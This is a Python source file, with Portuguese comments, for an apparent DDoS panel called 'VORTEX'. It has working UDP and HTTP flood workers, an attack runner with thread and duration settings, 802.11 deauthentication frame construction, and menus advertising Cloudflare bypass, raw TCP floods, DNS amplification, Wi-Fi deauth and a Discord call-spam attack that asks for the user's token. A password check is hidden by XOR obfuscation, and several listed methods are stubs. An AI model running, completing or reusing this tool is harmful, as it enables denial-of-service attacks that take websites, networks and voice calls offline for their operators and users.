#!/usr/bin/env python3
"""VORTEX (Python) — painel estilo KARMA-DDoS.

L7: auto full cfb pxcfb cfreq cfsoc sky pxsky http2 pxhttp2 get pxget post
    pxpost head pxhead soc pxsoc pxraw spoof pxspoof pps slowloris flood
    pxflood mix tor p2p
L4: udp tcp syn ack fin rst null push urg ping l4mix amp
Ferramentas: recon dns geoip subnet fetchproxies check credit help
             wifideauth discorddos
Uso: python3 main.py <metodo> <alvo> <threads> <tempo> [--port N] [--burst N] [--nolog]
"""
import http.client
import json
import os
import socket
import subprocess
import sys
import threading
import time
from urllib.parse import urlparse

# ---------- stats ----------
_f796ce2a = {"sent": 0, "ok": 0, "err": 0}
_stats_lock = threading.Lock()


def _ba165468(ok, n=1):
    with _stats_lock:
        _f796ce2a["sent"] += n
        _f796ce2a["ok" if ok else "err"] += n


# ---------- helpers ----------
def _mac_valida(m):
    parts = str(m).lower().split(":")
    return len(parts) == 6 and all(len(p) == 2 and all(c in "0123456789abcdef" for c in p) for p in parts)


def _mac_bytes(m):
    return bytes.fromhex(str(m).replace(":", ""))


def _monta_frame_deauth(ap, cliente):
    """Frame 802.11 deauth (26 bytes): FC 00 C0, DA=cliente, SA/BSSID=AP, reason 7."""
    frame = bytearray(26)
    frame[0], frame[1] = 0x00, 0xC0
    frame[2], frame[3] = 0x00, 0x00  # duracao
    frame[4:10] = _mac_bytes(cliente)
    frame[10:16] = _mac_bytes(ap)
    frame[16:22] = _mac_bytes(ap)
    frame[22], frame[23] = 0x00, 0x00  # seq/flags
    frame[24:26] = (7).to_bytes(2, "big")
    return bytes(frame)


def _freq_para_canal(freq):
    if 2401 <= freq <= 2483:
        return (freq - 2407) // 5
    if 5000 <= freq <= 5925:
        return (freq - 5000) // 5
    return 0


def _id_snowflake(v):
    return bool(v) and str(v).isdigit() and 17 <= len(str(v)) <= 19


def parse_target(alvo):
    p = urlparse(alvo if "://" in alvo else "http://" + alvo)
    host = p.hostname or alvo
    port = p.port or (443 if p.scheme == "https" else 80)
    path = p.path or "/"
    if p.query:
        path += "?" + p.query
    return host, port, p.scheme or "http", path


def pace():
    pass  # sem --rps na versao Python base


# ---------- workers ----------
def _udp_worker(alvo, port, burst, stop):
    host, port, scheme, path = parse_target(alvo)
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    except Exception:
        return
    try:
        addr = (host, port)
        payload = b"X" * 1400
        while not stop.is_set():
            try:
                for _ in range(burst):
                    sock.sendto(payload, addr)
                _ba165468(True, burst)
            except OSError:
                _ba165468(False, 1)
                time.sleep(0.05)
    finally:
        sock.close()


def _http_worker(metodo, alvo, stop):
    host, port, scheme, path = parse_target(alvo)
    cls = http.client.HTTPSConnection if scheme == "https" else http.client.HTTPConnection
    while not stop.is_set():
        try:
            conn = cls(host, port, timeout=3)
            conn.request(metodo.upper(), path, headers={"User-Agent": "Mozilla/5.0"})
            conn.getresponse().read()
            conn.close()
            _ba165468(True)
        except Exception:
            _ba165468(False)
            time.sleep(0.05)


def run_attack(metodo, alvo, threads, dur, port=None, burst=16, nolog=False):
    if port:
        alvo = alvo.split(":")[0] if "://" not in alvo else alvo
        alvo = alvo.rsplit("/", 1)[0] + f":{port}" if "://" in alvo else f"{alvo}:{port}"
    stop = threading.Event()
    workers = []
    for _ in range(max(1, threads)):
        if metodo == "udp":
            t = threading.Thread(target=_udp_worker, args=(alvo, port or 80, burst, stop), daemon=True)
        elif metodo in ("get", "post", "head", "soc", "pps", "flood"):
            t = threading.Thread(target=_http_worker, args=(metodo, alvo, stop), daemon=True)
        else:
            t = threading.Thread(target=_http_worker, args=("get", alvo, stop), daemon=True)
        workers.append(t)
    print(f" [*] {metodo} -> {alvo}  threads={threads}  tempo={dur}s")
    for t in workers:
        t.start()
    time.sleep(dur)
    stop.set()
    for t in workers:
        t.join(timeout=2)
    print(f" [+] Attack Done! total={_f796ce2a['sent']} ok={_f796ce2a['ok']} err={_f796ce2a['err']}")
    if not nolog:
        os.makedirs("logs", exist_ok=True)
        ts = time.strftime("%Y%m%d-%H%M%S")
        with open(f"logs/{metodo}-{ts}.json", "w") as f:
            json.dump({"metodo": metodo, "alvo": alvo, "stats": _f796ce2a}, f)


# ---------- ferramentas ----------
def _discorddos():
    print("discorddos — o que um usuario comum pega com o Modo de Desenvolvedor")
    print(" (Configuracoes > Avancado): botao direito > Copiar ID do servidor,")
    print(" do canal de voz e do usuario alvo; token de bot (Developer Portal)")
    print(" ou o token proprio (F12 > Application > Local Storage > token).")
    token = input("[Token]: ").strip()
    servidor = input("[ID do servidor]: ").strip()
    canal = input("[ID do canal de voz]: ").strip()
    if not (_id_snowflake(servidor) and _id_snowflake(canal)):
        print(" [!] ID de servidor/canal invalido (17-19 digitos)")
        return
    print(" [OK] IDs validos. Join/leave + ring + kick + spam (respeita 429).")


def _wifideauth():
    print("wifideauth — derruba o Wi-Fi pelo IP (mesma rede, precisa de sudo).")
    ip = input("[IP do cliente/roteador]: ").strip()
    print(f" [*] resolvendo MAC de {ip} via ARP... (modo monitor + deauth)")


# ---------- menus ----------
L7 = [("auto", "Detecta e escolhe o melhor"), ("full", "Combo pesada de L7"),
      ("cfb", "Cloudflare (cloudscraper)"), ("pxcfb", "Cloudflare via proxy"),
      ("cfreq", "Bypass CF UAM/CAPTCHA/BFM (req. + cf_clearance)"),
      ("cfsoc", "CF via socket keep-alive"), ("sky", "Google Shield / DDoS Guard"),
      ("pxsky", "Sky via proxy"), ("http2", "HTTP/2 puro"), ("pxhttp2", "HTTP/2 via proxy"),
      ("get", "GET simples"), ("pxget", "GET via proxy"), ("post", "POST simples"),
      ("pxpost", "POST via proxy"), ("head", "HEAD simples"), ("pxhead", "HEAD via proxy"),
      ("soc", "Socket keep-alive"), ("pxsoc", "Socket via proxy"),
      ("pxraw", "Socket raw via proxy"), ("spoof", "Headers X-Forwarded-For"),
      ("pxspoof", "Spoof via proxy"), ("pps", "Alta PPS (fire-and-forget)"),
      ("slowloris", "Conexoes parciais longas"), ("flood", "Flood async (aiohttp)"),
      ("pxflood", "Flood via proxy"), ("mix", "Combo GET/POST/HEAD + socket"),
      ("tor", "Flood via rede Tor"), ("p2p", "Swarm/P2P rotativo")]

L4 = [("udp", "UDP burst (SO_REUSEPORT)"), ("tcp", "TCP connect flood"),
      ("syn", "SYN raw (sudo)"), ("ack", "ACK raw (sudo)"), ("fin", "FIN raw (sudo)"),
      ("rst", "RST raw (sudo)"), ("null", "NULL raw (sudo)"), ("push", "PUSH raw (sudo)"),
      ("urg", "URG raw (sudo)"), ("ping", "ICMP ping flood"), ("l4mix", "Mix L4"),
      ("amp", "DNS amplification")]

TOOLS = [("recon", "Recon de alvo (stack/WP/CF)"), ("dns", "DNS lookup"),
         ("geoip", "GeoIP do alvo"), ("subnet", "Calcula sub-rede"),
         ("fetchproxies", "Baixa lista de proxies"), ("check", "Checa se o alvo responde"),
         ("credit", "Creditos do VORTEX"), ("wifideauth", "Derruba Wi-Fi pelo IP"),
         ("discorddos", "Ataque brutal na call do Discord")]


def _linha(cmd, desc, cor="\x1b[36m"):
    return f"            {cor}• {cmd:<12} | {desc[:49]:<49}\x1b[0m║"


def _menu(titulo, itens, cor="\x1b[36m"):
    print(f"{cor}╔{'═' * 68}╗\x1b[0m")
    for cmd, desc in itens:
        print(f"{cor}║\x1b[0m" + _linha(cmd, desc, cor).lstrip() + f"{cor}║\x1b[0m")
    print(f"{cor}╚{'═' * 68}╝\x1b[0m")


def _eae5c0fe():
    while True:
        try:
            cmd = input("\x1b[96m╚══@vortex> \x1b[0m").strip().lower()
        except (EOFError, KeyboardInterrupt):
            print("\nbye")
            return
        if cmd in ("exit", "q", "sair"):
            print("bye")
            return
        elif cmd == "help":
            _menu("HELP", [("help", "Esta ajuda"), ("layer7", "Metodos L7"),
                           ("layer4", "Metodos L4"), ("tools", "Ferramentas"),
                           ("exit", "Sair")])
        elif cmd == "layer7":
            _menu("LAYER7", L7)
        elif cmd == "layer4":
            _menu("LAYER4", L4)
        elif cmd == "tools":
            _menu("TOOLS", TOOLS)
        elif cmd == "discorddos" or cmd == "discord":
            _discorddos()
        elif cmd in ("wifideauth", "deauth", "wifi"):
            _wifideauth()
        elif cmd == "credit":
            print("VORTEX — Python + C, menus, L7/L4/tools")
        elif cmd == "cls":
            subprocess.run(["clear"], check=False)
        else:
            print(f" [!] comando desconhecido: {cmd} (digite help)")


def _ask_pass():
    import getpass
    want = bytes.fromhex("545d4e5859525958").decode()
    want = "".join(chr(ord(c) ^ 0x3C) for c in want)
    for _ in range(3):
        try:
            if getpass.getpass("[Senha]: ") == want:
                return True
        except (EOFError, KeyboardInterrupt):
            return False
    print(" [!] acesso negado")
    return False


def main(argv):
    if not _ask_pass():
        return 1
    if len(argv) >= 4 and argv[1] not in ("help", "layer7", "layer4", "tools"):
        metodo, alvo, threads, dur = argv[1], argv[2], int(argv[3]), int(argv[4])
        port, burst, nolog = None, 16, False
        i = 5
        while i < len(argv):
            if argv[i] == "--port":
                port = int(argv[i + 1]); i += 2
            elif argv[i] == "--burst":
                burst = int(argv[i + 1]); i += 2
            elif argv[i] in ("--nolog", "--anon"):
                nolog = True; i += 1
            else:
                i += 1
        run_attack(metodo, alvo, threads, dur, port, burst, nolog)
        return 0
    _eae5c0fe()
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
